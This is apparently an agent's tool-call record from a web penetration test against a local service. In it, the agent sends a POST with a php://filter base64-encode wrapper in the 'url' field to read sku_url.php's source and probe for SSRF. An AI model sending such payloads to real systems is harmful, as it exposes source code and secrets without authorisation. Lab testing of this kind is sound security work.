# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~1s返回，观察是否返回base64内容或SSRF端口拒绝信息","directly_call_identifier":"php_filter_sku_url_read","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=php://filter/convert.base64-encode/resource=sku_url.php","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

